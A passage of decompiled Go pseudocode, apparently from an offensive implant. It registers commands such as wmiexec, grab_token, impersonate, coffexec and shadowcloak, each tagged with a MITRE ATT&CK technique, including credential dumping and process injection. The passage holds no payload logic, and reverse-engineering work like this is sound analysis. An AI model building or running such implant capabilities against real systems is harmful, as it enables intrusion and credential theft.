  v797.Technique.cap = 1;
  v808 = v797;
  memset(&v796.Technique, 0, sizeof(v796.Technique));
  v796.Tactic = sDefenseEvasion;
  v925 = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
  (*v925)[0].len = 62;
  (*v925)[0].str = (uint8 *)"Create or Modify System Process: Windows Service (T1543 - 003)";
  v796.Technique.array = (string *)v925;
  v796.Technique.len = 1;
  v796.Technique.cap = 1;
  v848 = v796;
  v680 = (`[2]interface {}` *)runtime.newobject(&`RTYPE_[2]interface {}`);
  v335 = runtime.convT(&RTYPE_main.MitreStruct, &v808);
  v336 = (`interface {}` *)v680;
  (*v680)[0].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v337 = runtime.gcWriteBarrier2();
    *v337 = (void *)v335;
    v337[1] = v336->data;
  }
  v336->data = (void *)v335;
  v338 = runtime.convT(&RTYPE_main.MitreStruct, &v848);
  v339 = (`interface {}` *)v680;
  (*v680)[1].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v340 = runtime.gcWriteBarrier2();
    *v340 = (void *)v338;
    v340[1] = v339[1].data;
  }
  v339[1].data = (void *)v338;
  v341 = (`interface {}` **)runtime.mapassign_faststr(&`RTYPE_map[string][]interface {}`, v730, "sccreate", 8);
  v341[1] = (`interface {}` *)&unk_2;
  v341[2] = (`interface {}` *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v343 = runtime.gcWriteBarrier2();
    v342 = (`interface {}` *)v680;
    *v343 = v680;
    v343[1] = *v341;
  }
  else
  {
    v342 = (`interface {}` *)v680;
  }
  *v341 = v342;
  memset(&v794.Technique, 0, sizeof(v794.Technique));
  v794.Tactic = sDefenseEvasion;
  v926 = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
  (*v926)[0].len = 62;
  (*v926)[0].str = (uint8 *)"Create or Modify System Process: Windows Service (T1543 - 003)";
  v794.Technique.array = (string *)v926;
  v794.Technique.len = 1;
  v794.Technique.cap = 1;
  v848 = v794;
  v679 = (`[1]interface {}` *)runtime.newobject(&`RTYPE_[1]interface {}`);
  v344 = runtime.convT(&RTYPE_main.MitreStruct, &v848);
  v345 = (`interface {}` *)v679;
  (*v679)[0].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v346 = runtime.gcWriteBarrier2();
    *v346 = (void *)v344;
    v346[1] = v345->data;
  }
  v345->data = (void *)v344;
  v347 = (`interface {}` **)runtime.mapassign_faststr(&`RTYPE_map[string][]interface {}`, v730, "scdelete", 8);
  v347[1] = (`interface {}` *)&unk_1;
  v347[2] = (`interface {}` *)&unk_1;
  if ( dword_B89DB0 != 0 )
  {
    v349 = runtime.gcWriteBarrier2();
    v348 = (`interface {}` *)v679;
    *v349 = v679;
    v349[1] = *v347;
  }
  else
  {
    v348 = (`interface {}` *)v679;
  }
  *v347 = v348;
  memset(&v793.Technique, 0, sizeof(v793.Technique));
  v793.Tactic = sDefenseEvasion;
  v927 = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
  (*v927)[0].len = 62;
  (*v927)[0].str = (uint8 *)"Create or Modify System Process: Windows Service (T1543 - 003)";
  v793.Technique.array = (string *)v927;
  v793.Technique.len = 1;
  v793.Technique.cap = 1;
  v848 = v793;
  v678 = (`[1]interface {}` *)runtime.newobject(&`RTYPE_[1]interface {}`);
  v350 = runtime.convT(&RTYPE_main.MitreStruct, &v848);
  v351 = (`interface {}` *)v678;
  (*v678)[0].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v352 = runtime.gcWriteBarrier2();
    *v352 = (void *)v350;
    v352[1] = v351->data;
  }
  v351->data = (void *)v350;
  v353 = (`interface {}` **)runtime.mapassign_faststr(&`RTYPE_map[string][]interface {}`, v730, "scdivert", 8);
  v353[1] = (`interface {}` *)&unk_1;
  v353[2] = (`interface {}` *)&unk_1;
  if ( dword_B89DB0 != 0 )
  {
    v355 = runtime.gcWriteBarrier2();
    v354 = (`interface {}` *)v678;
    *v355 = v678;
    v355[1] = *v353;
  }
  else
  {
    v354 = (`interface {}` *)v678;
  }
  *v353 = v354;
  memset(&v792.Technique, 0, sizeof(v792.Technique));
  v792.Tactic = sDiscoveryTa000;
  v928 = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
  (*v928)[0].len = 25;
  (*v928)[0].str = (uint8 *)"Process Discovery (T1057)";
  v792.Technique.array = (string *)v928;
  v792.Technique.len = 1;
  v792.Technique.cap = 1;
  v848 = v792;
  v677 = (`[1]interface {}` *)runtime.newobject(&`RTYPE_[1]interface {}`);
  v356 = runtime.convT(&RTYPE_main.MitreStruct, &v848);
  v357 = (`interface {}` *)v677;
  (*v677)[0].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v358 = runtime.gcWriteBarrier2();
    *v358 = (void *)v356;
    v358[1] = v357->data;
  }
  v357->data = (void *)v356;
  v359 = (`interface {}` **)runtime.mapassign_faststr(&`RTYPE_map[string][]interface {}`, v730, "psgrep", 6);
  v359[1] = (`interface {}` *)&unk_1;
  v359[2] = (`interface {}` *)&unk_1;
  if ( dword_B89DB0 != 0 )
  {
    v361 = runtime.gcWriteBarrier2();
    v360 = (`interface {}` *)v677;
    *v361 = v677;
    v361[1] = *v359;
  }
  else
  {
    v360 = (`interface {}` *)v677;
  }
  *v359 = v360;
  memset(&v791.Technique, 0, sizeof(v791.Technique));
  v791.Tactic = sDiscoveryTa000;
  v929 = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
  (*v929)[0].len = 32;
  (*v929)[0].str = (uint8 *)"Network Service Scanning (T1046)";
  v791.Technique.array = (string *)v929;
  v791.Technique.len = 1;
  v791.Technique.cap = 1;
  v848 = v791;
  v676 = (`[1]interface {}` *)runtime.newobject(&`RTYPE_[1]interface {}`);
  v362 = runtime.convT(&RTYPE_main.MitreStruct, &v848);
  v363 = (`interface {}` *)v676;
  (*v676)[0].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v364 = runtime.gcWriteBarrier2();
    *v364 = (void *)v362;
    v364[1] = v363->data;
  }
  v363->data = (void *)v362;
  v365 = (`interface {}` **)runtime.mapassign_faststr(&`RTYPE_map[string][]interface {}`, v730, "portscan", 8);
  v365[1] = (`interface {}` *)&unk_1;
  v365[2] = (`interface {}` *)&unk_1;
  if ( dword_B89DB0 != 0 )
  {
    v367 = runtime.gcWriteBarrier2();
    v366 = (`interface {}` *)v676;
    *v367 = v676;
    v367[1] = *v365;
  }
  else
  {
    v366 = (`interface {}` *)v676;
  }
  *v365 = v366;
  memset(&v790.Technique, 0, sizeof(v790.Technique));
  v790.Tactic = sDiscoveryTa000;
  v930 = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
  (*v930)[0].len = 31;
  (*v930)[0].str = (uint8 *)"Network Share Discovery (T1135)";
  v790.Technique.array = (string *)v930;
  v790.Technique.len = 1;
  v790.Technique.cap = 1;
  v848 = v790;
  v675 = (`[1]interface {}` *)runtime.newobject(&`RTYPE_[1]interface {}`);
  v368 = runtime.convT(&RTYPE_main.MitreStruct, &v848);
  v369 = (`interface {}` *)v675;
  (*v675)[0].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v370 = runtime.gcWriteBarrier2();
    *v370 = (void *)v368;
    v370[1] = v369->data;
  }
  v369->data = (void *)v368;
  v371 = (`interface {}` **)runtime.mapassign_faststr(&`RTYPE_map[string][]interface {}`, v730, "netshares", 9);
  v371[1] = (`interface {}` *)&unk_1;
  v371[2] = (`interface {}` *)&unk_1;
  if ( dword_B89DB0 != 0 )
  {
    v373 = runtime.gcWriteBarrier2();
    v372 = (`interface {}` *)v675;
    *v373 = v675;
    v373[1] = *v371;
  }
  else
  {
    v372 = (`interface {}` *)v675;
  }
  *v371 = v372;
  memset(&v789.Technique, 0, sizeof(v789.Technique));
  v789.Tactic = sExecutionTa000;
  v931 = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
  (*v931)[0].len = 42;
  (*v931)[0].str = (uint8 *)"Windows Management Instrumentation (T1047)";
  v789.Technique.array = (string *)v931;
  v789.Technique.len = 1;
  v789.Technique.cap = 1;
  v848 = v789;
  v674 = (`[1]interface {}` *)runtime.newobject(&`RTYPE_[1]interface {}`);
  v374 = runtime.convT(&RTYPE_main.MitreStruct, &v848);
  v375 = (`interface {}` *)v674;
  (*v674)[0].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v376 = runtime.gcWriteBarrier2();
    *v376 = (void *)v374;
    v376[1] = v375->data;
  }
  v375->data = (void *)v374;
  v377 = (`interface {}` **)runtime.mapassign_faststr(&`RTYPE_map[string][]interface {}`, v730, "wmiquery", 8);
  v377[1] = (`interface {}` *)&unk_1;
  v377[2] = (`interface {}` *)&unk_1;
  if ( dword_B89DB0 != 0 )
  {
    v379 = runtime.gcWriteBarrier2();
    v378 = (`interface {}` *)v674;
    *v379 = v674;
    v379[1] = *v377;
  }
  else
  {
    v378 = (`interface {}` *)v674;
  }
  *v377 = v378;
  memset(&v788.Technique, 0, sizeof(v788.Technique));
  v788.Tactic = sExecutionTa000;
  v932 = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
  (*v932)[0].len = 42;
  (*v932)[0].str = (uint8 *)"Windows Management Instrumentation (T1047)";
  v788.Technique.array = (string *)v932;
  v788.Technique.len = 1;
  v788.Technique.cap = 1;
  v848 = v788;
  v673 = (`[1]interface {}` *)runtime.newobject(&`RTYPE_[1]interface {}`);
  v380 = runtime.convT(&RTYPE_main.MitreStruct, &v848);
  v381 = (`interface {}` *)v673;
  (*v673)[0].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v382 = runtime.gcWriteBarrier2();
    *v382 = (void *)v380;
    v382[1] = v381->data;
  }
  v381->data = (void *)v380;
  v383 = (`interface {}` **)runtime.mapassign_faststr(&`RTYPE_map[string][]interface {}`, v730, "wmiexec", 7);
  v383[1] = (`interface {}` *)&unk_1;
  v383[2] = (`interface {}` *)&unk_1;
  if ( dword_B89DB0 != 0 )
  {
    v385 = runtime.gcWriteBarrier2();
    v384 = (`interface {}` *)v673;
    *v385 = v673;
    v385[1] = *v383;
  }
  else
  {
    v384 = (`interface {}` *)v673;
  }
  *v383 = v384;
  memset(&v786.Technique, 0, sizeof(v786.Technique));
  v786.Tactic = sPrivilegeEscal;
  v933 = (`[2]string` *)runtime.newobject(&`RTYPE_[2]string`);
  (*v933)[0].len = 33;
  (*v933)[0].str = (uint8 *)"Valid Accounts (T1078 - 002, 003)";
  (*v933)[1].len = 44;
  (*v933)[1].str = (uint8 *)"Access Token Manipulation (T1134 - 001, 003)";
  v786.Technique.array = (string *)v933;
  v786.Technique.len = 2;
  v786.Technique.cap = 2;
  v848 = v786;
  v672 = (`[1]interface {}` *)runtime.newobject(&`RTYPE_[1]interface {}`);
  v386 = runtime.convT(&RTYPE_main.MitreStruct, &v848);
  v387 = (`interface {}` *)v672;
  (*v672)[0].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v388 = runtime.gcWriteBarrier2();
    *v388 = (void *)v386;
    v388[1] = v387->data;
  }
  v387->data = (void *)v386;
  v389 = (`interface {}` **)runtime.mapassign_faststr(&`RTYPE_map[string][]interface {}`, v730, "grab_token", 10);
  v389[1] = (`interface {}` *)&unk_1;
  v389[2] = (`interface {}` *)&unk_1;
  if ( dword_B89DB0 != 0 )
  {
    v391 = runtime.gcWriteBarrier2();
    v390 = (`interface {}` *)v672;
    *v391 = v672;
    v391[1] = *v389;
  }
  else
  {
    v390 = (`interface {}` *)v672;
  }
  *v389 = v390;
  memset(&v785.Technique, 0, sizeof(v785.Technique));
  v785.Tactic = sPrivilegeEscal;
  v934 = (`[2]string` *)runtime.newobject(&`RTYPE_[2]string`);
  (*v934)[0].len = 33;
  (*v934)[0].str = (uint8 *)"Valid Accounts (T1078 - 002, 003)";
  (*v934)[1].len = 44;
  (*v934)[1].str = (uint8 *)"Access Token Manipulation (T1134 - 001, 003)";
  v785.Technique.array = (string *)v934;
  v785.Technique.len = 2;
  v785.Technique.cap = 2;
  v848 = v785;
  v671 = (`[1]interface {}` *)runtime.newobject(&`RTYPE_[1]interface {}`);
  v392 = runtime.convT(&RTYPE_main.MitreStruct, &v848);
  v393 = (`interface {}` *)v671;
  (*v671)[0].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v394 = runtime.gcWriteBarrier2();
    *v394 = (void *)v392;
    v394[1] = v393->data;
  }
  v393->data = (void *)v392;
  v395 = (`interface {}` **)runtime.mapassign_faststr(&`RTYPE_map[string][]interface {}`, v730, "impersonate", 11);
  v395[1] = (`interface {}` *)&unk_1;
  v395[2] = (`interface {}` *)&unk_1;
  if ( dword_B89DB0 != 0 )
  {
    v397 = runtime.gcWriteBarrier2();
    v396 = (`interface {}` *)v671;
    *v397 = v671;
    v397[1] = *v395;
  }
  else
  {
    v396 = (`interface {}` *)v671;
  }
  *v395 = v396;
  memset(&v784.Technique, 0, sizeof(v784.Technique));
  v784.Tactic = sDefenseEvasion;
  v935 = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
  (*v935)[0].len = 36;
  (*v935)[0].str = (uint8 *)"Process Injection (T1055 - 001, 002)";
  v784.Technique.array = (string *)v935;
  v784.Technique.len = 1;
  v784.Technique.cap = 1;
  v848 = v784;
  v670 = (`[1]interface {}` *)runtime.newobject(&`RTYPE_[1]interface {}`);
  v398 = runtime.convT(&RTYPE_main.MitreStruct, &v848);
  v399 = (`interface {}` *)v670;
  (*v670)[0].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v400 = runtime.gcWriteBarrier2();
    *v400 = (void *)v398;
    v400[1] = v399->data;
  }
  v399->data = (void *)v398;
  v401 = (`interface {}` **)runtime.mapassign_faststr(&`RTYPE_map[string][]interface {}`, v730, "coffexec", 8);
  v401[1] = (`interface {}` *)&unk_1;
  v401[2] = (`interface {}` *)&unk_1;
  if ( dword_B89DB0 != 0 )
  {
    v403 = runtime.gcWriteBarrier2();
    v402 = (`interface {}` *)v670;
    *v403 = v670;
    v403[1] = *v401;
  }
  else
  {
    v402 = (`interface {}` *)v670;
  }
  *v401 = v402;
  memset(&v782.Technique, 0, sizeof(v782.Technique));
  v782.Tactic = sDiscoveryTa000;
  v936 = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
  (*v936)[0].len = 25;
  (*v936)[0].str = (uint8 *)"Process Discovery (T1057)";
  v782.Technique.array = (string *)v936;
  v782.Technique.len = 1;
  v782.Technique.cap = 1;
  v848 = v782;
  v669 = (`[1]interface {}` *)runtime.newobject(&`RTYPE_[1]interface {}`);
  v404 = runtime.convT(&RTYPE_main.MitreStruct, &v848);
  v405 = (`interface {}` *)v669;
  (*v669)[0].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v406 = runtime.gcWriteBarrier2();
    *v406 = (void *)v404;
    v406[1] = v405->data;
  }
  v405->data = (void *)v404;
  v407 = (`interface {}` **)runtime.mapassign_faststr(&`RTYPE_map[string][]interface {}`, v730, "list_modules", 12);
  v407[1] = (`interface {}` *)&unk_1;
  v407[2] = (`interface {}` *)&unk_1;
  if ( dword_B89DB0 != 0 )
  {
    v409 = runtime.gcWriteBarrier2();
    v408 = (`interface {}` *)v669;
    *v409 = v669;
    v409[1] = *v407;
  }
  else
  {
    v408 = (`interface {}` *)v669;
  }
  *v407 = v408;
  memset(&v781.Technique, 0, sizeof(v781.Technique));
  v781.Tactic = sDiscoveryTa000;
  v937 = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
  (*v937)[0].len = 25;
  (*v937)[0].str = (uint8 *)"Process Discovery (T1057)";
  v781.Technique.array = (string *)v937;
  v781.Technique.len = 1;
  v781.Technique.cap = 1;
  v848 = v781;
  v668 = (`[1]interface {}` *)runtime.newobject(&`RTYPE_[1]interface {}`);
  v410 = runtime.convT(&RTYPE_main.MitreStruct, &v848);
  v411 = (`interface {}` *)v668;
  (*v668)[0].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v412 = runtime.gcWriteBarrier2();
    *v412 = (void *)v410;
    v412[1] = v411->data;
  }
  v411->data = (void *)v410;
  v413 = (`interface {}` **)runtime.mapassign_faststr(&`RTYPE_map[string][]interface {}`, v730, "list_exports", 12);
  v413[1] = (`interface {}` *)&unk_1;
  v413[2] = (`interface {}` *)&unk_1;
  if ( dword_B89DB0 != 0 )
  {
    v415 = runtime.gcWriteBarrier2();
    v414 = (`interface {}` *)v668;
    *v415 = v668;
    v415[1] = *v413;
  }
  else
  {
    v414 = (`interface {}` *)v668;
  }
  *v413 = v414;
  memset(&v780.Technique, 0, sizeof(v780.Technique));
  v780.Tactic = sExecutionTa000;
  v938 = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
  (*v938)[0].len = 52;
  (*v938)[0].str = (uint8 *)"Command and Scripting Interpreter (T1059 - 001, 003)";
  v780.Technique.array = (string *)v938;
  v780.Technique.len = 1;
  v780.Technique.cap = 1;
  v848 = v780;
  v667 = (`[1]interface {}` *)runtime.newobject(&`RTYPE_[1]interface {}`);
  v416 = runtime.convT(&RTYPE_main.MitreStruct, &v848);
  v417 = (`interface {}` *)v667;
  (*v667)[0].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v418 = runtime.gcWriteBarrier2();
    *v418 = (void *)v416;
    v418[1] = v417->data;
  }
  v417->data = (void *)v416;
  v419 = (`interface {}` **)runtime.mapassign_faststr(&`RTYPE_map[string][]interface {}`, v730, "suspended_run", 13);
  v419[1] = (`interface {}` *)&unk_1;
  v419[2] = (`interface {}` *)&unk_1;
  if ( dword_B89DB0 != 0 )
  {
    v421 = runtime.gcWriteBarrier2();
    v420 = (`interface {}` *)v667;
    *v421 = v667;
    v421[1] = *v419;
  }
  else
  {
    v420 = (`interface {}` *)v667;
  }
  *v419 = v420;
  memset(&v779.Technique, 0, sizeof(v779.Technique));
  v779.Tactic = sExecutionTa000;
  v939 = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
  (*v939)[0].len = 46;
  (*v939)[0].str = (uint8 *)"Command and Scripting Interpreter (1059 - 001)";
  v779.Technique.array = (string *)v939;
  v779.Technique.len = 1;
  v779.Technique.cap = 1;
  v848 = v779;
  v666 = (`[1]interface {}` *)runtime.newobject(&`RTYPE_[1]interface {}`);
  v422 = runtime.convT(&RTYPE_main.MitreStruct, &v848);
  v423 = (`interface {}` *)v666;
  (*v666)[0].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v424 = runtime.gcWriteBarrier2();
    *v424 = (void *)v422;
    v424[1] = v423->data;
  }
  v423->data = (void *)v422;
  v425 = (`interface {}` **)runtime.mapassign_faststr(&`RTYPE_map[string][]interface {}`, v730, "sharpinline", 11);
  v425[1] = (`interface {}` *)&unk_1;
  v425[2] = (`interface {}` *)&unk_1;
  if ( dword_B89DB0 != 0 )
  {
    v427 = runtime.gcWriteBarrier2();
    v426 = (`interface {}` *)v666;
    *v427 = v666;
    v427[1] = *v425;
  }
  else
  {
    v426 = (`interface {}` *)v666;
  }
  *v425 = v426;
  memset(&v778.Technique, 0, sizeof(v778.Technique));
  v778.Tactic = sDiscoveryTa000;
  v940 = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
  (*v940)[0].len = 46;
  (*v940)[0].str = (uint8 *)"System Network Configuration Discovery (T1016)";
  v778.Technique.array = (string *)v940;
  v778.Technique.len = 1;
  v778.Technique.cap = 1;
  v848 = v778;
  v665 = (`[1]interface {}` *)runtime.newobject(&`RTYPE_[1]interface {}`);
  v428 = runtime.convT(&RTYPE_main.MitreStruct, &v848);
  v429 = (`interface {}` *)v665;
  (*v665)[0].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v430 = runtime.gcWriteBarrier2();
    *v430 = (void *)v428;
    v430[1] = v429->data;
  }
  v429->data = (void *)v428;
  v431 = (`interface {}` **)runtime.mapassign_faststr(&`RTYPE_map[string][]interface {}`, v730, &unk_84C1AD, 3);
  v431[1] = (`interface {}` *)&unk_1;
  v431[2] = (`interface {}` *)&unk_1;
  if ( dword_B89DB0 != 0 )
  {
    v433 = runtime.gcWriteBarrier2();
    v432 = (`interface {}` *)v665;
    *v433 = v665;
    v433[1] = *v431;
  }
  else
  {
    v432 = (`interface {}` *)v665;
  }
  *v431 = v432;
  memset(&v777.Technique, 0, sizeof(v777.Technique));
  v777.Tactic = sCredentialAcce;
  v941 = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
  (*v941)[0].len = 33;
  (*v941)[0].str = (uint8 *)"OS Credential Dumping (T1003.001)";
  v777.Technique.array = (string *)v941;
  v777.Technique.len = 1;
  v777.Technique.cap = 1;
  v848 = v777;
  v664 = (`[1]interface {}` *)runtime.newobject(&`RTYPE_[1]interface {}`);
  v434 = runtime.convT(&RTYPE_main.MitreStruct, &v848);
  v435 = (`interface {}` *)v664;
  (*v664)[0].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v436 = runtime.gcWriteBarrier2();
    *v436 = (void *)v434;
    v436[1] = v435->data;
  }
  v435->data = (void *)v434;
  v437 = (`interface {}` **)runtime.mapassign_faststr(&`RTYPE_map[string][]interface {}`, v730, "shadowcloak", 11);
  v437[1] = (`interface {}` *)&unk_1;
  v437[2] = (`interface {}` *)&unk_1;
  if ( dword_B89DB0 != 0 )
  {
    v439 = runtime.gcWriteBarrier2();
    v438 = (`interface {}` *)v664;
    *v439 = v664;
    v439[1] = *v437;
  }
  else
  {
    v438 = (`interface {}` *)v664;
  }
  *v437 = v438;
  memset(&v776.Technique, 0, sizeof(v776.Technique));
  v776.Tactic = sExecutionTa000;
  v942 = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
  (*v942)[0].len = 48;
  (*v942)[0].str = (uint8 *)"System Services: Service Execution (T1569 - 002)";
  v776.Technique.array = (string *)v942;
  v776.Technique.len = 1;
  v776.Technique.cap = 1;
  v848 = v776;
  v663 = (`[1]interface {}` *)runtime.newobject(&`RTYPE_[1]interface {}`);
  v440 = runtime.convT(&RTYPE_main.MitreStruct, &v848);
  v441 = (`interface {}` *)v663;
  (*v663)[0].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v442 = runtime.gcWriteBarrier2();
    *v442 = (void *)v440;
    v442[1] = v441->data;
  }
  v441->data = (void *)v440;
  v443 = (`interface {}` **)runtime.mapassign_faststr(&`RTYPE_map[string][]interface {}`, v730, "scstart", 7);
  v443[1] = (`interface {}` *)&unk_1;
  v443[2] = (`interface {}` *)&unk_1;
  if ( dword_B89DB0 != 0 )
  {
    v445 = runtime.gcWriteBarrier2();
    v444 = (`interface {}` *)v663;
    *v445 = v663;
    v445[1] = *v443;
  }
  else
  {
    v444 = (`interface {}` *)v663;
  }
  *v443 = v444;
  memset(&v775.Technique, 0, sizeof(v775.Technique));
  v775.Tactic = sDiscoveryTa000;
  v943 = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
  (*v943)[0].len = 46;
  (*v943)[0].str = (uint8 *)"System Network Configuration Discovery (T1016)";
  v775.Technique.array = (string *)v943;
  v775.Technique.len = 1;
  v775.Technique.cap = 1;
  v848 = v775;
  v662 = (`[1]interface {}` *)runtime.newobject(&`RTYPE_[1]interface {}`);
  v446 = runtime.convT(&RTYPE_main.MitreStruct, &v848);
  v447 = (`interface {}` *)v662;
  (*v662)[0].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v448 = runtime.gcWriteBarrier2();
    *v448 = (void *)v446;
    v448[1] = v447->data;
  }
  v447->data = (void *)v446;
  v449 = (`interface {}` **)runtime.mapassign_faststr(&`RTYPE_map[string][]interface {}`, v730, "netstat", 7);
  v449[1] = (`interface {}` *)&unk_1;
  v449[2] = (`interface {}` *)&unk_1;
  if ( dword_B89DB0 != 0 )
  {
    v451 = runtime.gcWriteBarrier2();
    v450 = (`interface {}` *)v662;
    *v451 = v662;
    v451[1] = *v449;
  }
  else
  {
    v450 = (`interface {}` *)v662;
  }
  *v449 = v450;
  memset(&v774.Technique, 0, sizeof(v774.Technique));
  v774.Tactic = sDiscoveryTa000;
  v944 = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
  (*v944)[0].len = 46;
  (*v944)[0].str = (uint8 *)"System Network Configuration Discovery (T1016)";
  v774.Technique.array = (string *)v944;
  v774.Technique.len = 1;
  v774.Technique.cap = 1;
  v848 = v774;
  v661 = (`[1]interface {}` *)runtime.newobject(&`RTYPE_[1]interface {}`);
  v452 = runtime.convT(&RTYPE_main.MitreStruct, &v848);
  v453 = (`interface {}` *)v661;
  (*v661)[0].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v454 = runtime.gcWriteBarrier2();
    *v454 = (void *)v452;
    v454[1] = v453->data;
  }
  v453->data = (void *)v452;
  v455 = (`interface {}` **)runtime.mapassign_faststr(&`RTYPE_map[string][]interface {}`, v730, "routes", 6);
  v455[1] = (`interface {}` *)&unk_1;
  v455[2] = (`interface {}` *)&unk_1;
  if ( dword_B89DB0 != 0 )
  {
    v457 = runtime.gcWriteBarrier2();
    v456 = (`interface {}` *)v661;
    *v457 = v661;
    v457[1] = *v455;
  }
  else
  {
    v456 = (`interface {}` *)v661;
  }
  *v455 = v456;
  memset(&v773.Technique, 0, sizeof(v773.Technique));
  v773.Tactic = sDiscoveryTa000;
  v945 = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
  (*v945)[0].len = 46;
  (*v945)[0].str = (uint8 *)"System Network Configuration Discovery (T1016)";
  v773.Technique.array = (string *)v945;
  v773.Technique.len = 1;
  v773.Technique.cap = 1;
  v848 = v773;
  v660 = (`[1]interface {}` *)runtime.newobject(&`RTYPE_[1]interface {}`);
  v458 = runtime.convT(&RTYPE_main.MitreStruct, &v848);
  v459 = (`interface {}` *)v660;
  (*v660)[0].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v460 = runtime.gcWriteBarrier2();
    *v460 = (void *)v458;
    v460[1] = v459->data;
  }
  v459->data = (void *)v458;
  v461 = (`interface {}` **)runtime.mapassign_faststr(&`RTYPE_map[string][]interface {}`, v730, "local_sessions", 14);
  v461[1] = (`interface {}` *)&unk_1;
  v461[2] = (`interface {}` *)&unk_1;
  if ( dword_B89DB0 != 0 )
  {
    v463 = runtime.gcWriteBarrier2();
    v462 = (`interface {}` *)v660;
    *v463 = v660;
    v463[1] = *v461;
  }
  else
  {
    v462 = (`interface {}` *)v660;
  }
  *v461 = v462;
  memset(&v771.Technique, 0, sizeof(v771.Technique));
  v771.Tactic = sDiscoveryTa000;
  v946 = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
  (*v946)[0].len = 46;
  (*v946)[0].str = (uint8 *)"System Network Configuration Discovery (T1016)";
  v771.Technique.array = (string *)v946;
  v771.Technique.len = 1;
  v771.Technique.cap = 1;
  v848 = v771;
  v659 = (`[1]interface {}` *)runtime.newobject(&`RTYPE_[1]interface {}`);
  v464 = runtime.convT(&RTYPE_main.MitreStruct, &v848);
  v465 = (`interface {}` *)v659;
  (*v659)[0].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v466 = runtime.gcWriteBarrier2();
    *v466 = (void *)v464;
    v466[1] = v465->data;
  }
  v465->data = (void *)v464;
  v467 = (`interface {}` **)runtime.mapassign_faststr(&`RTYPE_map[string][]interface {}`, v730, "query_session", 13);
  v467[1] = (`interface {}` *)&unk_1;
  v467[2] = (`interface {}` *)&unk_1;
  if ( dword_B89DB0 != 0 )
  {
    v469 = runtime.gcWriteBarrier2();
    v468 = (`interface {}` *)v659;
    *v469 = v659;
    v469[1] = *v467;
  }
  else
  {
    v468 = (`interface {}` *)v659;
  }
  *v467 = v468;
  memset(&v770.Technique, 0, sizeof(v770.Technique));
  v770.Tactic = sDiscoveryTa000;
  `p_[7]string` = (`[7]string` *)runtime.newobject(&`RTYPE_[7]string`);
  (*`p_[7]string`)[0].len = 36;
  (*`p_[7]string`)[0].str = (uint8 *)"Account Discovery (T1087 - 001, 002)";
  (*`p_[7]string`)[1].len = 30;
  (*`p_[7]string`)[1].str = (uint8 *)"Domain Trust Discovery (T1482)";
  (*`p_[7]string`)[2].len = 36;
  (*`p_[7]string`)[2].str = (uint8 *)"File and Directory Discovery (T1083)";
  (*`p_[7]string`)[3].len = 46;
  (*`p_[7]string`)[3].str = (uint8 *)"Permission Groups Discovery (T1069 - 001, 002)";
  (*`p_[7]string`)[4].len = 31;
  (*`p_[7]string`)[4].str = (uint8 *)"Remote System Discovery (T1018)";
  (*`p_[7]string`)[5].len = 36;
  (*`p_[7]string`)[5].str = (uint8 *)"System Information Discovery (T1082)";
  (*`p_[7]string`)[6].len = 35;
  (*`p_[7]string`)[6].str = (uint8 *)"System Owner/User Discovery (T1033)";
  v770.Technique.array = (string *)`p_[7]string`;
  v770.Technique.len = 7;
  v770.Technique.cap = 7;
  v848 = v770;
  v658 = (`[1]interface {}` *)runtime.newobject(&`RTYPE_[1]interface {}`);
  v470 = runtime.convT(&RTYPE_main.MitreStruct, &v848);
  v471 = (`interface {}` *)v658;
  (*v658)[0].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v472 = runtime.gcWriteBarrier2();
    *v472 = (void *)v470;
    v472[1] = v471->data;
  }
